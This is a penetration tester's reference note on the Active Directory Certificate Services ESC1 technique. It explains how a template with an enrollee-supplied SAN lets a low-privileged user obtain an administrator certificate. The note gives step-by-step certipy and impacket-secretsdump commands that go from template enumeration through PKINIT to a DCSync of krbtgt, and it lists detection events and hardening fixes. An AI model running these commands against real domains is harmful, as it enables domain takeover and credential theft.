---
note_id: AD-4C-12
title: "ADCS ESC1"
type: technique
phase: privesc
mitre: [T1649]
impact_tier: standard
state_modifying: false
tools: [certipy, certify]
canvas_node_id: 95ed7463a627
tags: [active-directory, technique, phase/privesc, mitre/T1649]
---

# ADCS ESC1

**MITRE:** `T1649`  |  **Phase:** `privesc`  |  **Tools:** `certipy`, `certify`
> **Detection:** Certificate issuance (4886/4887) for an unexpected UPN.

---

### Affected object / attribute
**Certificate template** with **enrollee-supplied SAN**, **Client Authentication EKU**, and low-priv enrolment rights.

### Concept (deep)
The template allows the requester to specify a **Subject Alternative Name**. The attacker requests a certificate with `administrator@corp.local` as the SAN. The CA issues a certificate that authenticates as the Domain Admin. The certificate is then used with **PKINIT** to obtain a TGT and the account’s NT hash.

### Attack flow (Mermaid)
```mermaid
sequenceDiagram
    participant A as lowpriv
    participant CA as ADCS
    A->>CA: CSR with SAN=administrator
    CA-->>A: Certificate with admin identity
    A->>A: PKINIT → TGT → NT hash
    A->>A: DCSync / DA
```

### Exhaustive commands
```bash
# ── Enumerate to find the vulnerable template ───────────────────────
certipy find -u lowpriv@corp.local -p 'Password123!' \
  -dc-ip 10.10.10.5 -vulnerable -stdout

# ── Request the certificate ──────────────────────────────────────────
certipy req -u lowpriv@corp.local -p 'Password123!' \
  -dc-ip 10.10.10.5 -ca CORP-CA \
  -template VulnerableTemplate \
  -upn administrator@corp.local \
  -sid S-1-5-21-X-500
# Writes administrator.pfx

# ── Authenticate with the PFX ────────────────────────────────────────
certipy auth -pfx administrator.pfx \
  -username administrator -domain corp.local -dc-ip 10.10.10.5
# Returns the NT hash and a TGT

# ── DCSync with the obtained hash ────────────────────────────────────
impacket-secretsdump -just-dc-user krbtgt \
  corp.local/administrator@10.10.10.5 -hashes :<nt>
```

### Impact
- **Domain Admin NT hash and TGT** in a single enrolment.

### Detection and defensive measures
- **4886/4887** with **SAN ≠ requester**.
- Require **manager approval** (`CT_FLAG_PEND_ALL_REQUESTS`) and remove the **ENROLLEE_SUPPLIES_SUBJECT** flag.
- **Enforce SID binding** (KB5014754 full enforcement).

---

## Connections
- **Parent MOC:** [[04c - AD CS Exploitation Pipeline]]
- **Upstream / Prerequisites:** [[AD CS ESC taxonomy overview]] *(template SAN)*, [[AD CS ESC4 (template ACL control)]] *(unlock SAN flag)*
- **Related Concepts:** [[AD CS ESC2 (broad certificate purpose)]], [[AD CS ESC4 (template ACL control)]], [[AD CS ESC6 (CA-wide SAN policy)]], [[AD CS ESC taxonomy overview]]
- **Tools Used:** [[Certipy]], [[Certify]]
- **Visual Map:** [[AD.canvas]]
